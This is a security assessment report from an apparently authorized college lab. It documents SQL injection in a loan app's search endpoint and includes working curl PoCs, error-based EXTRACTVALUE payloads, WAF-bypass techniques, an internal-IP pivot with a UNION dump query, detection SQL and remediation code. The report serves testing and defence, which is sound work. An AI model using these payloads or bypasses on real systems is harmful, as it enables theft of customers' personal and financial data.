# Finding 01 — SQL Injection in Loan Request Search

**Project:** FlexiCred application security assessment (authorized college lab)
**Application:** Customer-facing loan app — `https://s15.loan.flexicred.world`
**Endpoint:** `GET /api/requests/search?q=<input>`
**Vulnerable component (leaked in stack trace):** `com.flexicred.loanapp.repo.RawRequestDao.searchByApplicant(RawRequestDao.java:35)`
**Tested as:** `sarthi.darji8` — a self-registered, email+mobile-verified customer account (**not** the shared `demo` account)
**Assessment date:** 2026-12-10

---

## Finding name
Error-based SQL Injection in the loan-request search parameter (`q`), including the "empty input" variant.

## Description
The loan search feature builds its SQL query by **string concatenation** of the user-supplied `q` value directly into a `LIKE` clause:

```
SELECT id, reference, applicant_name, loan_type, amount_paise, status
FROM shop_s15.loan_requests
WHERE applicant_name LIKE '%<q>%'
```

The value of `q` is not parameterized and not escaped, so any SQL metacharacter in `q` changes the structure of the executed statement. This was confirmed three independent ways:

1. **"No input is also an input."** Submitting an empty search (`q=`) is still an input: it is concatenated into `LIKE '%%'`, which matches every row. The endpoint returns the **entire `loan_requests` table (51 rows)** belonging to all customers — not just the caller's.
2. **Quote break-out.** A single quote (`q='`) makes the statement invalid; the server returns **HTTP 500** and reflects the exact failing query, disclosing the schema name `shop_s15` and the data-access class.
3. **Error-based extraction.** A crafted `EXTRACTVALUE()` payload forces MariaDB to evaluate an arbitrary sub-query and leak the result inside an XPATH error message (e.g. the live DB version `10.11.19-MariaDB`). The same primitive extracts arbitrary table/column data (see `dump.py`).

## Impact
- **Confidentiality (High):** Any authenticated customer can read **every other customer's** loan data (names, references, loan types, amounts, statuses) via the empty query, and can exfiltrate **arbitrary data from the `shop_s15` schema** (customer PII — e.g. the leaked customer email `asha.rao@examp…` — PAN/bank fields, credentials) via error-based injection.
- **Integrity / Availability:** The injection point reaches the DB with a concatenated statement; depending on DB privileges and WAF coverage, it enables further read/write and denial-of-service escalation. A WAF blocks some keywords (`UNION`, `database()`, etc.), but error-based read already succeeds through it, so the WAF is a partial control, not a fix.
- **Information disclosure:** Verbose 500 error pages reveal the full SQL statement, schema (`shop_s15`), DAO class/line, and framework stack — a roadmap for an attacker.

## Severity
**Critical** — CVSS 3.1 Base **8.8 (High)**
`AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`
(Network-reachable, low complexity, requires only a self-registered customer account, no user interaction, full read of all tenants' data with escalation potential.)

## Demonstration evidence / Proof-of-Concept

> Reproducible script: `task1_sqli.py` (logs in as `sarthi.darji8`, runs all steps).
> Screenshots: `task1-ss/01_baseline.png … 04_extractvalue.png`.
> All PoCs use the registered `sarthi.darji8` account, **not** demo credentials.

**Setup — authenticate as a real customer:**
```bash
curl -sk -c jar.txt --resolve s15.loan.flexicred.world:443:203.0.113.10 \
  -H 'content-type: application/json' \
  -d '{"username":"sarthi.darji8","password":"REDACTED_PASSWORD","admin":false}' \
  https://s15.loan.flexicred.world/api/auth/login
```

**Step 0 — Baseline (normal feature):** `q=Demo` → HTTP 200, 21 matching rows. *(screenshot `01_baseline.png`)*

**Step 1 — "No input is also an input":**
```bash
curl -sk -b jar.txt --resolve s15.loan.flexicred.world:443:203.0.113.10 \
  "https://s15.loan.flexicred.world/api/requests/search?q="
```
→ HTTP 200, **51 rows** = the whole table, all customers. *(screenshot `02_no_input.png`)*

**Step 2 — Proof of injection (quote break-out):**
```bash
curl -sk -b jar.txt --resolve s15.loan.flexicred.world:443:203.0.113.10 \
  "https://s15.loan.flexicred.world/api/requests/search?q=%27"
```
→ HTTP 500, response reflects:
`... WHERE applicant_name LIKE '%'%'` and `BadSqlGrammarException`, disclosing schema `shop_s15` and `RawRequestDao.java:35`. *(screenshot `03_sql_error.png`)*

**Step 3 — Logic control (comment break-out):** `q=zzz'-- -` → HTTP 200 `[]` (the trailing `%'` is commented out, proving we control the `WHERE` clause).

**Step 4 — Data exfiltration (error-based):**
```bash
# payload (URL-encoded):  x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,@@version)))#
curl -sk -b jar.txt --resolve s15.loan.flexicred.world:443:203.0.113.10 \
  "https://s15.loan.flexicred.world/api/requests/search?q=x%27%20ORDER%20BY%20(SELECT%20EXTRACTVALUE(1%2CCONCAT(0x7e%2C%40%40version)))%23"
```
→ HTTP 500 `XPATH syntax error: '~10.11.19-MariaDB-0+deb12u1-log'`. *(screenshot `04_extractvalue.png`)*
Full-value extraction (hex + chunked, bypasses the 32-char XPATH cap and the WAF) is implemented in `dump.py` / `pan.py`.

## Detection query
**Web/app access-log detection** — flag requests to the search endpoint carrying SQL metacharacters or error-based signatures, and 500s on that route:
```sql
-- SIEM / log table: flexicred_access_log(ts, user, path, query, status)
SELECT ts, user, query, status
FROM flexicred_access_log
WHERE path = '/api/requests/search'
  AND ( query LIKE '%\'%' ESCAPE '\'       -- single quote
     OR LOWER(query) LIKE '%extractvalue%'
     OR LOWER(query) LIKE '%updatexml%'
     OR LOWER(query) LIKE '%union%'
     OR LOWER(query) LIKE '%order by%'
     OR LOWER(query) LIKE '%0x7e%'
     OR status = 500 )                       -- SQL errors surface as 500
ORDER BY ts DESC;
```
**Documented blind spot:** error-based blind extraction that stays within valid syntax (e.g. boolean/`SUBSTRING` probes that return HTTP 200) leaves **no 500 and no obvious keyword** when the attacker avoids blocked words — so keyword/500 rules miss slow blind exfiltration. Robust detection needs DB-level query logging (`general_log` / audit plugin) on `shop_s15`, alerting on `LIKE '%%'` full-table scans from the app user and on `EXTRACTVALUE/UPDATEXML` appearing in application-issued statements.

## Fix
**Root cause:** untrusted input concatenated into SQL in `RawRequestDao.searchByApplicant`. Fix with parameterization + defense in depth.

1. **Parameterize the query (primary fix).** Never concatenate `q`. Using Spring `JdbcTemplate`:
   ```java
   // VULNERABLE:
   // String sql = "SELECT ... WHERE applicant_name LIKE '%" + q + "%'";
   // jdbc.queryForList(sql);

   // FIXED — bound parameter, wildcards added to the VALUE not the SQL:
   String sql = "SELECT id, reference, applicant_name, loan_type, amount_paise, status "
              + "FROM loan_requests "
              + "WHERE applicant_name LIKE ? "
              + "AND owner_id = ? ";              // see #2
   String term = "%" + q.replace("!","!!").replace("%","!%").replace("_","!_") + "%";
   jdbc.queryForList(sql, term + " ESCAPE '!'", currentUserId);
   ```
   (Equivalently a JPA/`@Query` with a named `:term` parameter, or `PreparedStatement.setString`.)
2. **Add the missing ownership filter.** The query has no `owner_id`/`customer_id` scope, so even without injection the empty query leaks all tenants' rows (related Broken Access Control). Always constrain results to the authenticated caller server-side.
3. **Least privilege DB account.** The app's MariaDB user should have `SELECT` only on the specific tables/columns it needs — no cross-schema access — limiting blast radius if another injection appears.
4. **Suppress verbose errors.** Return a generic error to clients; never reflect the SQL statement, schema, or stack trace. Map `BadSqlGrammarException` to a logged-internally / HTTP 400 generic response.
5. **Keep the WAF as a secondary control,** not the fix — it already fails open to error-based reads.

> Exact remediation patch will be provided against the shared source once `RawRequestDao.java` is available; the change is to replace the concatenated `LIKE` string with the bound-parameter version above and add the `owner_id` predicate.

---

# Finding 01-A — WAF analysis, schema enumeration & internal-network disclosure (SQLi escalation)

> This extends Finding 01. Same endpoint, same injection point. It documents how far the vulnerability can be pushed through the WAF, the data that was actually enumerated, and the internal infrastructure it leaks. Evidence: `task1-ss/05_waf_schema_internal_ip.png`; scripts `recon2.py`, `ip_leak.py`.

## Finding name
Error-based SQLi escalation — WAF-constrained extraction, live schema enumeration, and internal IP/hostname disclosure from the database.

## Description
The injection reaches the database through an **nginx + ModSecurity-style WAF**. Mapping the filter by sending each token through the injection point shows a **keyword/anomaly-scoring blocklist**, not a fix:

| Blocked at proxy (HTTP 403) | Allowed through to the DB |
|---|---|
| `database()`, `schema()`, `user()`, `current_user()` | `@@version`, `version()`, `@@hostname`, `@@bind_address` |
| `information_schema`, `UNION`, `sleep()` | `SELECT`, `FROM`, `WHERE`, `LIMIT` |
| (and a per-request anomaly score — too many SQL keywords in one query = 403) | `GROUP_CONCAT`, `SUBSTRING`, `HEX`, `EXTRACTVALUE`, `UPDATEXML`, `performance_schema`, `0x7e` |

Because `EXTRACTVALUE`, `SELECT`/`FROM`, `SUBSTRING` and `HEX` are allowed, **error-based blind extraction still works through the WAF.** Using a hex + chunked `SUBSTRING` read (to beat both the 32-char XPATH cap and the anomaly score), the following was enumerated live:

- **Schema:** `shop_s15` (disclosed in the 500 error of Finding 01).
- **Tables proven to exist** (confirmed by `COUNT(*)` leak): `loan_requests` (57 rows), `customers` (25), `notifications` (44), `accounts` (26). *Full `information_schema` enumeration is blocked at the proxy — see blind spot below.*
- **DB engine:** `10.11.19-MariaDB-0+deb12u1-log` on `debian-linux-gnu / x86_64`, port `3306`.
- **Internal network disclosure:** `@@bind_address = 172.16.20.31`, `@@hostname = appdb.flexicred.internal` → internal subnet **172.16.20.0/24** and an internal DNS domain `*.flexicred.internal`.

## Impact
- **Confidential data extraction despite the WAF** — error-based reads of `customers`/`accounts` (PII, bank fields) succeed through the proxy; the WAF only slows, not stops, exfiltration.
- **Internal-network disclosure → full WAF bypass.** The leaked internal IP/hostname and subnet let an in-network tester map `s15.loan.flexicred.world` directly to the backend (hosts record / `curl --resolve`), reaching the application **behind** the nginx WAF. With the WAF removed from the path, the blocked `UNION` / `information_schema` / `database()` payloads all work, enabling complete schema enumeration and bulk `UNION`-based dumping. The search query is known to have **6 columns** (`id, reference, applicant_name, loan_type, amount_paise, status`), so `… UNION SELECT c1..c6 FROM shop_s15.customers-- -` dumps arbitrary tables once the WAF is out of the path.

## Severity
**Critical** — the internal-IP disclosure converts a WAF-mitigated High into an unmitigated full-database compromise for any attacker with (or able to reach) the internal network. CVSS unchanged from Finding 01 at the proxy (8.8); **effectively 9.8** from inside the network.

## Demonstration evidence / Proof-of-Concept
- `recon2.py` — logs in as `sarthi.darji8`, prints the WAF keyword map and enumerates existing tables.
- `ip_leak.py` — leaks `@@bind_address`, `@@hostname`, OS/arch via WAF-safe error-based payloads.
- Screenshot `task1-ss/05_waf_schema_internal_ip.png` — the three results on one card.
- **Internal direct-access recipe (for the Student VM, where the WAF is not in the path):**
  ```bash
  # map the vhost to the internal backend IP (confirm on the 172.16.20.0/24 subnet)
  curl -k --resolve s15.loan.flexicred.world:443:<INTERNAL_APP_IP> \
    -c jar.txt -H 'content-type: application/json' \
    -d '{"username":"sarthi.darji8","password":"REDACTED_PASSWORD","admin":false}' \
    https://s15.loan.flexicred.world/api/auth/login
  # now the WAF-blocked UNION works:
  curl -k --resolve s15.loan.flexicred.world:443:<INTERNAL_APP_IP> -b jar.txt \
    "https://s15.loan.flexicred.world/api/requests/search?q=' UNION SELECT table_name,table_schema,3,4,5,6 FROM information_schema.tables WHERE table_schema=database()-- -"
  ```

## Detection query
```sql
-- Through the proxy: WAF 403 spikes from one authenticated session = enumeration/probing
SELECT user, COUNT(*) AS waf_blocks
FROM flexicred_access_log
WHERE path='/api/requests/search' AND status=403
GROUP BY user HAVING waf_blocks > 20;

-- DB-side (catches the error-based reads the WAF lets through):
-- alert on application-issued statements containing EXTRACTVALUE/UPDATEXML, or @@bind_address/@@hostname,
-- in the MariaDB general/audit log for user of shop_s15.
```
**Documented blind spot:** the WAF blocks `information_schema`, so **full table/column enumeration cannot be done through the proxy** — only tables confirmed by name-guessing + `COUNT(*)` are visible externally. This blind spot disappears entirely once the internal-IP pivot is used (direct backend access, no WAF), which is the whole point of the escalation. Error-based reads that keep the per-query keyword count low also stay under the anomaly-score threshold and generate **no 403**, so proxy-log 403 rules miss them.

## Fix
All of Finding 01's fixes (parameterization is the root fix) plus:
1. **Do not rely on the WAF** — it is bypassable by anomaly-score shaping and fully bypassed via the internal-IP pivot. Fix the query.
2. **Network segmentation** — the application backend should not be directly reachable on a flat internal subnet that testers/other tenants can route to; force all traffic (including internal) through the enforcing proxy, or run the WAF as a sidecar on the app host.
3. **Stop leaking internals** — the DB user should not be able to read `@@bind_address`/`@@hostname` is unavoidable, but suppressing verbose 500s (Finding 01 fix #4) removes the schema disclosure that seeds this chain; and the datasource should use the internal hostname only, with the app firewalled to the DB.
4. **Least-privilege DB account** (Finding 01 fix #3) caps what any surviving injection can read.
